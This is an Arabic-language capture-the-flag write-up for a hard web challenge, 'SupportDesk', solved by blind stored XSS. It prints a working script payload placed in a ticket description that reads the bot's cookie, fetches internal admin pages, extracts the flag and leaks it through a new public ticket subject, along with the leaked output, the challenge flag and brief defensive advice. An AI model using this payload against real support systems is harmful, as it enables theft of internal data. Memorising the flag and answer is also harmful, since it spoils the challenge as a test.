# SupportDesk — Blind XSS

| التصنيف | الصعوبة | النقاط | الهدف | العلم |
|---|---|:---:|---|---|
| Web | صعب | 450 | http://18.185.109.103:8007/ | `MOI{bl1nd_xss_3xf1ltr4t3s_1nt3rn4l_p4n3l}` |

## وصف التحدي
نظام تذاكر دعم («SupportDesk»). المستخدم يفتح تذكرة عبر `/submit` بحقول: البريد،
العنوان (Subject)، والوصف (Description). صفحة `/status` تعرض **العناوين فقط** للعموم،
بينما **الوصف لا يظهر إلا داخل لوحة الوكلاء الداخلية** التي يفتحها **بوت آلي**
(Headless Chrome على `http://127.0.0.1:8080/admin/...`). هذا **Blind XSS**: لا نرى
تنفيذ الحمولة مباشرةً.

> علاقة بالتحديات الأخرى: هذا هو تحدي **SupportDesk (450 نقطة)** على المنفذ 8007،
> وهو **منفصل** عن تحدي **DevTalk Forum — Stored XSS (250)** على المنفذ 8004
> (المجلد 03). في DevTalk العلمُ هو **كوكي** البوت؛ هنا كوكي البوت `HttpOnly` (فارغ لـ JS)
> والعلمُ مُخزَّن في صفحة داخلية `/admin/vault`.

## الفكرة
نحقن `<script>` في **الوصف** (الحقل الذي يُعرَض بلا تنقية في اللوحة الداخلية). عند فتح
البوت للتذكرة يعمل السكربت بجلسته، فيجلب `/admin/vault` من داخل الشبكة الداخلية ويستخرج
العلم منها. لا حاجة لخادم تجميع خارجي: نُخرِج النتيجة بإنشاء **تذكرة جديدة عنوانها يحوي
العلم** — والعناوين ظاهرة في `/status` العامة (استرجاع داخل الهدف نفسه).

## خطوات الحل

1. حمولة في وصف التذكرة تجلب الصفحات الداخلية وتعيد إرسال العلم كعنوان تذكرة جديدة:
   ```html
   <script>(async()=>{
     let out="CK="+document.cookie+" URL="+location.href;
     for(let p of ["/admin","/admin/vault","/vault","/flag"]){
       try{let r=await fetch(p),t=await r.text(),m=t.match(/MOI\{[^}]*\}/);
           out+=" | "+p+"="+r.status+(m?(" FLAG:"+m[0]):"");}catch(e){}
     }
     await fetch("/submit",{method:"POST",
       headers:{"Content-Type":"application/x-www-form-urlencoded"},
       body:"subject="+encodeURIComponent("ZQX8:"+out.slice(0,190))+"&body=probe&email=x@x.co"});
   })()</script>
   ```

2. أرسل التذكرة وانتظر مرور البوت، ثم اقرأ `/status`:
   ```bash
   python exploit.py
   ```
   يظهر عنوان مُسرَّب:
   ```
   ZQX8:CK= URL=http://127.0.0.1:8080/admin/tickets/6976 | /admin=200
        | /admin/vault=200 FLAG:MOI{bl1nd_xss_3xf1ltr4t3s_1nt3rn4l_p4n3l} | ...
   ```
   لاحظ `CK=` فارغة (الكوكي `HttpOnly`)، فالعلم أتى من محتوى `/admin/vault` لا من الكوكي.

## العلم
```
MOI{bl1nd_xss_3xf1ltr4t3s_1nt3rn4l_p4n3l}
```

## ملاحظة دفاعية
- رمّز مخرجات محتوى المستخدم (output encoding) في لوحة الوكلاء، وفعّل **CSP** صارمة تمنع
  السكربتات المضمّنة و`fetch` لمصادر غير معتمدة.
- اعزل اللوحة الداخلية عن الخدمة العامة، ولا تجعل نقاطًا حسّاسة (`/admin/vault`) قابلة
  للوصول من سياق يعرض محتوى المستخدم.
